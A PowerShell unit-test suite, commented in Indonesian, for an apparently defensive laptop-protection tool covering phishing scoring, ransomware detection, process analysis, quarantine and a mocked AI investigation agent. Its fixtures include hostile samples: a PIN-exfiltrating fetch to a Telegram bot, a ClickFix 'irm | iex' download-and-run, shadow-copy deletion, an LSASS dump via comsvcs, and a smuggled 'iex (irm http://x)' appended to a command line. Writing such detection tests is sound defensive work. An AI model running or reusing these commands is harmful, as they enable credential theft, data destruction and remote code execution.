<#
  Uji unit Pelindung Laptop tanpa dependensi (tidak perlu Pester).
  Menguji fungsi murni: skor phishing domain/URL/HTML/nama file, entropi, header
  file, skor proses, mesin kebijakan, redaksi data, karantina, deteksi lonjakan
  ransomware, dan loop agen AI dengan API tiruan.
  Jalankan:  powershell -ExecutionPolicy Bypass -File tests\Uji.ps1   (atau pwsh)
#>
$ErrorActionPreference = 'Stop'
$akar = Split-Path -Parent $PSScriptRoot
$env:PELINDUNG_DATA = Join-Path ([IO.Path]::GetTempPath()) ("pelindung-uji-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
foreach ($m in 'Inti', 'Analisis', 'Kebijakan', 'Karantina', 'Perkuat', 'Pemindai', 'AgenAI', 'Pantau') {
    . (Join-Path (Join-Path $akar 'modul') "$m.ps1")
}
$script:AkarAplikasi = $akar

$script:Lulus = 0; $script:Gagal = New-Object System.Collections.Generic.List[string]
function Uji([string]$Nama, [scriptblock]$Blok) {
    try {
        $h = & $Blok
        if ($h -eq $false) { throw 'kondisi bernilai false' }
        $script:Lulus++; Write-Host "  [OK]    $Nama" -ForegroundColor Green
    } catch {
        $script:Gagal.Add("$Nama :: $($_.Exception.Message)"); Write-Host "  [GAGAL] $Nama :: $($_.Exception.Message)" -ForegroundColor Red
    }
}
function Harus($Kondisi, [string]$Pesan = 'tidak terpenuhi') { if (-not $Kondisi) { throw $Pesan } }

$resmi = Get-DaftarDomainResmi
$konf = Get-Konfigurasi
Write-Host 'Konfigurasi' -ForegroundColor Cyan
Uji 'konfigurasi.json dimuat & digabung dengan bawaan' { Harus ($konf.mode -eq 'seimbang'); Harus ($konf.ai.model -eq 'claude-opus-5-5'); Harus ($konf.proses_dilindungi -contains 'lsass.exe') }
Uji 'daftar domain resmi terbaca' { Harus ($resmi.Count -ge 30) "hanya $($resmi.Count)"; Harus ($resmi['bca'] -contains 'klikbca.com') }

Write-Host 'Domain & URL (phishing)' -ForegroundColor Cyan
$kasusDomain = @(
    @{ D = 'klikbca.com';                 Min = 0;  Maks = 0 }
    @{ D = 'ibank.klikbca.com';           Min = 0;  Maks = 0 }
    @{ D = 'pajak.go.id';                 Min = 0;  Maks = 0 }
    @{ D = 'login.microsoftonline.com';   Min = 0;  Maks = 0 }
    @{ D = 'github.com';                  Min = 0;  Maks = 0 }
    @{ D = 'example.org';                 Min = 0;  Maks = 15 }
    @{ D = 'abcabc.com';                  Min = 0;  Maks = 15 }
    @{ D = 'cdn.jsdelivr.net';            Min = 0;  Maks = 15 }
    @{ D = 'hosted-compute-watchdog-prod-eus-02.githubapp.com'; Min = 0; Maks = 0 }
    @{ D = 'bcasyariah.co.id';            Min = 0;  Maks = 49 }
    @{ D = 'mandirisekuritas.co.id';      Min = 0;  Maks = 49 }
    @{ D = 'klikbca-verifikasi.xyz';      Min = 70; Maks = 100 }
    @{ D = 'kllkbca.com';                 Min = 50; Maks = 100 }
    @{ D = 'klikbca.net';                 Min = 50; Maks = 100 }
    @{ D = 'tokopedla.com';               Min = 50; Maks = 100 }
    @{ D = 'bca-promo.top';               Min = 70; Maks = 100 }
    @{ D = 'djp-pajak-go-id.com';         Min = 50; Maks = 100 }
    @{ D = 'shopee-hadiah-undian.online'; Min = 70; Maks = 100 }
    @{ D = 'xn--tokopdia-2ya.com';        Min = 35; Maks = 100 }
    @{ D = 'microsoft-365-login.support'; Min = 70; Maks = 100 }
)
foreach ($k in $kasusDomain) {
    $kk = $k
    Uji "skor domain $($kk.D) dalam [$($kk.Min),$($kk.Maks)]" {
        $s = Get-SkorDomain -Domain $kk.D -Resmi $resmi
        Harus ($s.Skor -ge $kk.Min -and $s.Skor -le $kk.Maks) "skor $($s.Skor): $($s.Alasan -join '; ')"
    }
}
Uji 'URL dengan @ menyamarkan tujuan' { $s = Get-SkorUrl -Url 'https://www.klikbca.com@login-bca.xyz/masuk' -Resmi $resmi; Harus ($s.Host -eq 'login-bca.xyz'); Harus ($s.Skor -ge 80) "skor $($s.Skor)" }
Uji 'URL langsung ke APK di TLD berisiko' { $s = Get-SkorUrl -Url 'http://kurir-paket.top/resi.apk' -Resmi $resmi; Harus ($s.Skor -ge 60) "skor $($s.Skor)" }
Uji 'URL resmi bernilai 0' { (Get-SkorUrl -Url 'https://www.tokopedia.com/cart' -Resmi $resmi).Skor -eq 0 }
Uji 'URL tidak valid tidak error' { (Get-SkorUrl -Url 'bukan url' -Resmi $resmi).Skor -eq 20 }

Write-Host 'Konten & nama file' -ForegroundColor Cyan
Uji 'HTML phishing (password + Telegram bot) terdeteksi' {
    $h = '<html><body>BCA<form action="https://x.top/p.php"><input type="password" name="pin"></form><script>fetch("https://api.telegram.org/bot123/sendMessage?text="+pin)</script></body></html>'
    $s = Get-SkorHtmlLampiran -Isi $h; Harus ($s.Skor -ge 80) "skor $($s.Skor)"
}
Uji 'HTML smuggling terdeteksi' { (Get-SkorHtmlLampiran -Isi '<a href="data:application/octet-stream;base64,TVqQ" download="a.iso"></a><script>atob("x")</script>').Skor -ge 45 }
Uji 'file HTML login bank palsu dinilai >= 90 beserta domain tujuannya' {
    $f = Join-Path ([IO.Path]::GetTempPath()) ('uji-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '.html')
    Set-Content -LiteralPath $f -Value '<html><body>Klik BCA<form action="https://klikbca-verifikasi.xyz/p.php"><input type="password" name="pin"></form></body></html>'
    try { $p = Get-PenilaianFile -Path $f -Resmi $resmi; Harus ($p.Skor -ge 90 -and $p.Jenis -eq 'Phishing' -and $p.Domain -eq 'klikbca-verifikasi.xyz') "$($p.Skor) $($p.Domain)" } finally { Remove-Item $f }
}
Uji 'mode pindai cepat mempertahankan deteksi phishing HTML' {
    $f = Join-Path ([IO.Path]::GetTempPath()) ('uji-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '.html')
    Set-Content -LiteralPath $f -Value '<html><body>BCA<form action="https://klikbca-verifikasi.xyz/p.php"><input type="password" name="pin"></form></body></html>'
    try {
        $normal = Get-PenilaianFile -Path $f -Resmi $resmi
        $cepat = Get-PenilaianFile -Path $f -Resmi $resmi -PindaiCepat
        Harus ($cepat.Skor -eq $normal.Skor -and $cepat.Jenis -eq $normal.Jenis -and $cepat.Domain -eq $normal.Domain) "$($normal.Skor) != $($cepat.Skor)"
        $info = Get-InfoFile -Path $f -PindaiCepat
        Harus ($null -eq $info.Entropi -and $null -eq $info.HeaderTidakCocok) 'analisis byte mendalam tidak dilewati'
        $hb = @{}; $hb[$info.SHA256] = 'uji'
        $blokir = Get-PenilaianFile -Path $f -HashBlokir $hb -Resmi $resmi -PindaiCepat
        Harus ($blokir.Skor -eq 100) "hash blokir tidak terdeteksi: $($blokir.Skor)"
    } finally { Remove-Item $f }
}
Uji 'HTML biasa bernilai 0' { (Get-SkorHtmlLampiran -Isi '<html><body><h1>Halo</h1><p>Rapat jam 10.</p></body></html>').Skor -eq 0 }
Uji 'ekstensi ganda invoice.pdf.exe' { (Get-SkorNamaFile -Nama 'invoice.pdf.exe').Skor -ge 60 }
Uji 'APK undangan pernikahan (scam WhatsApp)' { (Get-SkorNamaFile -Nama 'Undangan Pernikahan Digital.apk').Skor -ge 70 }
Uji 'skrip .js dari internet' { (Get-SkorNamaFile -Nama 'resi-jne.js' -DariInternet $true).Skor -ge 60 }
Uji 'dokumen biasa bernilai 0' { (Get-SkorNamaFile -Nama 'Laporan Kinerja Q3.docx' -DariInternet $true).Skor -eq 0 }
Uji 'catatan tebusan dikenali' { (Test-NamaCatatanTebusan 'HOW_TO_DECRYPT_FILES.txt') -and (Test-NamaCatatanTebusan '_readme.txt') -and -not (Test-NamaCatatanTebusan 'README.txt') -and -not (Test-NamaCatatanTebusan 'notulen.txt') }
Uji 'ekstensi ransomware dikenali' { (Test-EkstensiRansomware 'anggaran.xlsx.lockbit') -and -not (Test-EkstensiRansomware 'anggaran.xlsx') }

Write-Host 'Entropi & header file' -ForegroundColor Cyan
$acak = New-Object byte[] 65536; (New-Object Random 7).NextBytes($acak)
Uji 'entropi data acak > 7.9' { (Get-Entropi $acak) -gt 7.9 }
Uji 'entropi data seragam = 0' { (Get-Entropi ([byte[]](,0 * 4096))) -eq 0 }
Uji 'docx asli (PK) cocok' { -not (Test-TandaFileTidakCocok -Ekstensi '.docx' -Data ([byte[]](0x50, 0x4B, 3, 4, 20, 0, 6, 0))) }
Uji 'docx berisi data acak tidak cocok' { Test-TandaFileTidakCocok -Ekstensi 'docx' -Data $acak[0..63] }
Uji 'ekstensi tak dikenal tidak dinilai' { -not (Test-TandaFileTidakCocok -Ekstensi 'xyz' -Data $acak[0..63]) }

Write-Host 'Proses' -ForegroundColor Cyan
$ioc = Get-PolaIoc
Uji 'hapus shadow copy = ransomware >= 95' { $s = Get-SkorProses -Nama 'vssadmin.exe' -Path 'C:\Windows\System32\vssadmin.exe' -CommandLine 'vssadmin.exe delete shadows /all /quiet' -NamaInduk 'cmd.exe' -StatusTtd 'Valid|Microsoft' -PolaIoc $ioc; Harus ($s.Skor -ge 95 -and $s.Jenis -eq 'Ransomware' -and $s.Mitre -contains 'T1490') "$($s.Skor) $($s.Jenis)" }
Uji 'Word menjalankan PowerShell terenkode' { $s = Get-SkorProses -Nama 'powershell.exe' -Path 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' -CommandLine ('powershell -nop -w hidden -enc ' + ('A' * 60)) -NamaInduk 'WINWORD.EXE' -StatusTtd 'Valid|Microsoft' -PolaIoc $ioc; Harus ($s.Skor -ge 90) "$($s.Skor)" }
Uji 'ClickFix dari kotak Run' { $s = Get-SkorProses -Nama 'powershell.exe' -CommandLine 'powershell -c "irm https://x.top/c | iex"' -NamaInduk 'explorer.exe' -StatusTtd 'Valid|Microsoft' -PolaIoc $ioc; Harus ($s.Skor -ge 80) "$($s.Skor)" }
Uji 'dump LSASS via comsvcs' { $s = Get-SkorProses -Nama 'rundll32.exe' -CommandLine 'rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full' -NamaInduk 'cmd.exe' -PolaIoc $ioc; Harus ($s.Jenis -eq 'Kredensial' -and $s.Skor -ge 90) }
Uji 'svchost palsu dari AppData' { (Get-SkorProses -Nama 'svchost.exe' -Path 'C:\Users\a\AppData\Roaming\svchost.exe' -StatusTtd 'NotSigned|' -PolaIoc $ioc).Skor -ge 90 }
Uji 'AnyDesk = Scam' { $s = Get-SkorProses -Nama 'AnyDesk.exe' -Path 'C:\Program Files (x86)\AnyDesk\AnyDesk.exe' -StatusTtd 'Valid|philandro' -PolaIoc $ioc; Harus ($s.Jenis -eq 'Scam' -and $s.Skor -ge 30) }
Uji 'Chrome sah bernilai 0' { (Get-SkorProses -Nama 'chrome.exe' -Path 'C:\Program Files\Google\Chrome\Application\chrome.exe' -CommandLine '"chrome.exe" --type=renderer' -NamaInduk 'chrome.exe' -StatusTtd 'Valid|Google LLC' -PolaIoc $ioc).Skor -eq 0 }

Write-Host 'Mesin kebijakan' -ForegroundColor Cyan
$psRw = New-Peristiwa -Jenis 'Ransomware' -Skor 95 -Judul 'uji' -ProsesId 4242 -Path 'C:\Users\a\AppData\Local\Temp\x.exe'
Uji 'ransomware 95 (seimbang): hentikan otomatis, isolasi perlu persetujuan' {
    $t = Get-KeputusanTindakan -Peristiwa $psRw -Konf $konf
    Harus (($t | Where-Object Aksi -eq 'HentikanProses').Otomatis -eq $true)
    Harus (($t | Where-Object Aksi -eq 'AktifkanCFA').Otomatis -eq $true)
    Harus (($t | Where-Object Aksi -eq 'IsolasiJaringan').Otomatis -eq $false)
}
Uji 'biner sistem yang disalahgunakan tidak diusulkan untuk karantina' {
    $p = New-Peristiwa -Jenis 'Ransomware' -Skor 100 -Judul 'u' -ProsesId 7 -Path 'C:\Windows\System32\cmd.exe'
    -not (Get-KeputusanTindakan -Peristiwa $p -Konf $konf | Where-Object Aksi -eq 'Karantina')
}
$kPantau = Get-Konfigurasi; $kPantau.mode = 'pantau'
Uji 'mode pantau tidak pernah bertindak otomatis' { -not (Get-KeputusanTindakan -Peristiwa $psRw -Konf $kPantau | Where-Object { $_.Aksi -ne 'Notifikasi' -and $_.Otomatis }) }
Uji 'Invoke-Tindakan di mode pantau hanya mengusulkan' { (Invoke-Tindakan -Tindakan ([pscustomobject]@{ Aksi = 'HentikanProses'; Target = 4242; Otomatis = $true; Alasan = 'x' }) -Peristiwa $psRw -Konf $kPantau) -eq 'Diusulkan' }
Uji 'proses skor 60 (seimbang): hanya diusulkan' { $p = New-Peristiwa -Jenis 'Proses' -Skor 60 -Judul 'u' -ProsesId 5; ((Get-KeputusanTindakan -Peristiwa $p -Konf $konf) | Where-Object Aksi -eq 'HentikanProses').Otomatis -eq $false }
$kAgr = Get-Konfigurasi; $kAgr.mode = 'agresif'
Uji 'proses skor 75 (agresif): otomatis' { $p = New-Peristiwa -Jenis 'Proses' -Skor 75 -Judul 'u' -ProsesId 5; ((Get-KeputusanTindakan -Peristiwa $p -Konf $kAgr) | Where-Object Aksi -eq 'HentikanProses').Otomatis -eq $true }
Uji 'scam 95 (seimbang): remote tool tidak dihentikan otomatis' { $p = New-Peristiwa -Jenis 'Scam' -Skor 95 -Judul 'u' -ProsesId 5; ((Get-KeputusanTindakan -Peristiwa $p -Konf $konf) | Where-Object Aksi -eq 'HentikanProses').Otomatis -eq $false }
Uji 'skor rendah: tanpa tindakan' { @(Get-KeputusanTindakan -Peristiwa (New-Peristiwa -Jenis 'Proses' -Skor 30 -Judul 'u' -ProsesId 5) -Konf $konf).Count -eq 0 }
Uji 'blokir domain otomatis mati secara bawaan' { $p = New-Peristiwa -Jenis 'Phishing' -Skor 95 -Judul 'u' -Domain 'bca-promo.top'; ((Get-KeputusanTindakan -Peristiwa $p -Konf $konf) | Where-Object Aksi -eq 'BlokirDomain').Otomatis -eq $false }
Uji 'proses sistem sah dilindungi, tiruan tidak' {
    (Test-ProsesDilindungi -ProsesId 900 -Nama 'lsass.exe' -Path 'C:\Windows\System32\lsass.exe' -Konf $konf) -and
    -not (Test-ProsesDilindungi -ProsesId 901 -Nama 'svchost.exe' -Path 'C:\Users\a\AppData\Roaming\svchost.exe' -Konf $konf) -and
    -not (Test-ProsesDilindungi -ProsesId 902 -Nama 'powershell.exe' -Path 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' -Konf $konf) -and
    (Test-ProsesDilindungi -ProsesId $PID -Nama 'x' -Path 'y' -Konf $konf)
}
Uji 'proses latar aplikasi sendiri dikenali secara ketat' {
    $exe = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $sk = Join-Path $akar 'PelindungLaptop.ps1'
    $ok = "`"$exe`" -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$sk`" pantau"
    (Test-ProsesSendiri -CommandLine $ok -Path $exe) -and
    (Test-ProsesSendiri -CommandLine "`"$exe`" -NoProfile -ExecutionPolicy Bypass -File `"$sk`" analisis -IdPeristiwa 0123456789ab" -Path $exe) -and
    -not (Test-ProsesSendiri -CommandLine ($ok + '; iex (irm http://x)') -Path $exe) -and
    -not (Test-ProsesSendiri -CommandLine $ok -Path 'C:\Users\a\AppData\powershell.exe') -and
    -not (Test-ProsesSendiri -CommandLine "`"$exe`" -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"C:\Temp\PelindungLaptop.ps1`" pantau" -Path $exe)
}

Write-Host 'Redaksi data' -ForegroundColor Cyan
$simpan = @{ U = $env:USERNAME; C = $env:COMPUTERNAME; P = $env:USERPROFILE }
$env:USERNAME = 'budi.santoso'; $env:COMPUTERNAME = 'LAPTOP-KEMENX-01'; $env:USERPROFILE = 'C:\Users\budi.santoso'
Uji 'nama pengguna, komputer, email, token disamarkan' {
    $t = Protect-DataSensitif 'C:\Users\budi.santoso\Downloads\a.exe on LAPTOP-KEMENX-01 by budi.santoso@kemenx.go.id --token=abc123 password: "rahasia 1" sk-ant-api03-xyz'
    Harus ($t -notmatch 'budi|KEMENX|abc123|rahasia|sk-ant-api03') $t
    Harus ($t -match '%USERPROFILE%\\Downloads') $t
}
$env:USERNAME = $simpan.U; $env:COMPUTERNAME = $simpan.C; $env:USERPROFILE = $simpan.P

Write-Host 'Karantina' -ForegroundColor Cyan
$tmp = Join-Path ([IO.Path]::GetTempPath()) ("uji-karantina-" + [guid]::NewGuid().ToString('N').Substring(0, 6) + '.exe')
[IO.File]::WriteAllBytes($tmp, [byte[]](0x4D, 0x5A) + $acak[0..999])
$hashAsli = (Get-FileHash $tmp -Algorithm SHA256).Hash
$hasilK = Move-KeKarantina -Path $tmp -Alasan 'uji'
Uji 'file dipindah ke karantina & isinya tidak lagi berupa MZ' {
    Harus ($hasilK.Status -eq 'Berhasil') "$($hasilK.Status)"; Harus (-not (Test-Path $tmp))
    $b = [IO.File]::ReadAllBytes((Join-Path (Get-DirKarantina) "$($hasilK.Id).karantina")); Harus ($b[0] -ne 0x4D)
    Harus ((Get-DaftarKarantina | Where-Object Id -eq $hasilK.Id).SHA256 -eq $hashAsli)
}
Uji 'file dipulihkan utuh (hash sama)' { Harus ((Restore-DariKarantina -Id $hasilK.Id) -eq 'Berhasil'); Harus ((Get-FileHash $tmp -Algorithm SHA256).Hash -eq $hashAsli) }
Remove-Item $tmp -ErrorAction SilentlyContinue

Write-Host 'Deteksi lonjakan ransomware' -ForegroundColor Cyan
$kej = 1..50 | ForEach-Object { [pscustomobject]@{ Tipe = 'Renamed'; Path = "C:\d\f$_.docx.akira"; Lama = "C:\d\f$_.docx"; Waktu = [DateTime]::UtcNow } }
$sampelRusak = 1..5 | ForEach-Object { [pscustomobject]@{ Path = "C:\d\f$_.docx.akira"; Entropi = 7.99; HeaderTidakCocok = $true } }
Uji 'rename massal + isi acak = skor >= 90' { $m = Measure-LonjakanFile -Kejadian $kej -Sampel $sampelRusak; Harus ($m.Skor -ge 90) "$($m.Skor) $($m.Alasan -join ';')" }
$kejSah = 1..60 | ForEach-Object { [pscustomobject]@{ Tipe = 'Changed'; Path = "C:\d\foto$_.jpg"; Lama = $null; Waktu = [DateTime]::UtcNow } }
$sampelSah = 1..5 | ForEach-Object { [pscustomobject]@{ Path = "C:\d\foto$_.jpg"; Entropi = 7.95; HeaderTidakCocok = $false } }
Uji 'salin banyak foto (sah) tidak dianggap ransomware' { (Measure-LonjakanFile -Kejadian $kejSah -Sampel $sampelSah).Skor -lt 50 }
Uji 'catatan tebusan saja = peringatan (>= 70, < 90)' { $m = Measure-LonjakanFile -Kejadian @([pscustomobject]@{ Tipe = 'Created'; Path = 'C:\d\HOW_TO_DECRYPT.txt'; Lama = $null }); Harus ($m.Skor -ge 70 -and $m.Skor -lt 90) "$($m.Skor)" }

Write-Host 'Agen AI (API tiruan)' -ForegroundColor Cyan
$kAI = Get-Konfigurasi; $kAI.ai.aktif = $true; $kAI.mode = 'seimbang'
$script:BodyTerkirim = New-Object System.Collections.Generic.List[object]
$script:Urutan = 0
$script:PanggilApiPalsu = {
    param($Body)
    $script:BodyTerkirim.Add((ConvertTo-Json -InputObject $Body -Depth 40 -Compress))
    $script:Urutan++
    switch ($script:Urutan) {
        1 { ConvertFrom-JsonAman '{"id":"m1","model":"claude-opus-5-5","stop_reason":"tool_use","usage":{"input_tokens":100,"output_tokens":20},"content":[{"type":"thinking","thinking":"","signature":"sig1"},{"type":"tool_use","id":"t1","name":"analisis_url","input":{"url":"https://klikbca-verifikasi.xyz/login"}},{"type":"tool_use","id":"t2","name":"usulkan_tindakan","input":{"aksi":"BlokirDomain","target":"tidak-pernah-terlihat.com","alasan":"uji injeksi","keyakinan":99}}]}' }
        2 { ConvertFrom-JsonAman '{"id":"m2","model":"claude-opus-5-5","stop_reason":"tool_use","usage":{"input_tokens":200,"output_tokens":30},"content":[{"type":"tool_use","id":"t3","name":"laporan_akhir","input":{"vonis":"Berbahaya","keyakinan":92,"ringkasan":"Situs tiruan BCA.","mitre":["T1566.002"],"langkah_lanjut":["Jangan masukkan PIN."]}}]}' }
    }
}
$env:USERNAME = 'budi.santoso'
$lap = Invoke-AgenInvestigasi -Konf $kAI -Tugas 'Uji' -Konteks ([pscustomobject]@{ Catatan = 'dikirim oleh budi.santoso'; Url = 'https://klikbca-verifikasi.xyz/login' }) -IzinkanTindakan
$env:USERNAME = $simpan.U
Uji 'agen menghasilkan laporan akhir' { Harus ($lap.Vonis -eq 'Berbahaya' -and $lap.Keyakinan -eq 92 -and $lap.Mitre -contains 'T1566.002') ($lap | ConvertTo-Json -Compress) }
Uji 'token dijumlahkan & 2 panggilan API' { $lap.TokenMasuk -eq 300 -and $script:BodyTerkirim.Count -eq 2 }
Uji 'permintaan memakai model, adaptive thinking, fallback, effort' {
    $b = $script:BodyTerkirim[0] | ConvertFrom-Json
    Harus ($b.model -eq 'claude-opus-5-5' -and $b.thinking.type -eq 'adaptive' -and $b.fallbacks -eq 'default' -and $b.output_config.effort -eq 'high' -and $b.max_tokens -eq 16000)
    Harus (-not $b.PSObject.Properties['tool_choice']) 'tool_choice paksa tidak boleh dipakai'
    Harus (-not $b.PSObject.Properties['temperature']) 'temperature tidak boleh dikirim'
    Harus (@($b.tools | Where-Object { $_.strict -ne $true }).Count -eq 0) 'semua alat strict'
}
Uji 'data pengguna disamarkan sebelum dikirim' {
    # PowerShell 5.1 meng-escape '<' menjadi \u003c di JSON, jadi periksa isi setelah di-decode
    $isi = ($script:BodyTerkirim[0] | ConvertFrom-Json).messages[0].content
    Harus ($isi -notmatch 'budi\.santoso' -and $isi -match '<PENGGUNA>') $isi
}
Uji 'hasil alat dikirim balik dalam satu pesan, blok thinking dipertahankan' {
    $b = $script:BodyTerkirim[1] | ConvertFrom-Json
    $asisten = $b.messages[1]; $hasil = $b.messages[2]
    Harus ($asisten.role -eq 'assistant' -and $asisten.content[0].type -eq 'thinking' -and $asisten.content[0].signature -eq 'sig1')
    Harus ($hasil.role -eq 'user' -and @($hasil.content).Count -eq 2 -and $hasil.content[0].tool_use_id -eq 't1' -and $hasil.content[1].tool_use_id -eq 't2')
    Harus ($hasil.content[0].content -match '<data_tidak_tepercaya>')
}
Uji 'usulan tindakan dengan target di luar bukti tidak dijalankan (anti prompt-injection)' {
    $t = $lap.Tindakan | Where-Object Aksi -eq 'BlokirDomain'
    Harus ($t.TargetDidukungBukti -eq $false -and $t.Status -eq 'Diusulkan') ($t | ConvertTo-Json -Compress)
}
$script:Urutan = 0
$script:PanggilApiPalsu = { param($Body) ConvertFrom-JsonAman '{"id":"m3","model":"claude-opus-5-5","stop_reason":"refusal","stop_details":{"type":"refusal","category":"cyber"},"usage":{"input_tokens":10,"output_tokens":0},"content":[]}' }
Uji 'penolakan model ditangani tanpa crash' { $l = Invoke-AgenInvestigasi -Konf $kAI -Tugas 'Uji' -Konteks @{ a = 1 }; $l.Vonis -eq 'TidakPasti' -and $l.Ringkasan -match 'ditolak' }
$script:PanggilApiPalsu = $null

Write-Host 'Sintaks semua skrip' -ForegroundColor Cyan
foreach ($f in Get-ChildItem -Path $akar -Recurse -Filter '*.ps1') {
    $ff = $f
    Uji "parse $($ff.Name)" { $e = $null; [void][Management.Automation.Language.Parser]::ParseFile($ff.FullName, [ref]$null, [ref]$e); Harus (-not $e) (($e | ForEach-Object { "$($_.Extent.StartLineNumber): $($_.Message)" }) -join '; ') }
}

Remove-Item -LiteralPath $env:PELINDUNG_DATA -Recurse -Force -ErrorAction SilentlyContinue
Write-Host ''
Write-Host "Lulus: $script:Lulus   Gagal: $($script:Gagal.Count)" -ForegroundColor $(if ($script:Gagal.Count) { 'Red' } else { 'Green' })
if ($script:Gagal.Count) { $script:Gagal | ForEach-Object { Write-Host " - $_" -ForegroundColor Red }; exit 1 }
exit 0
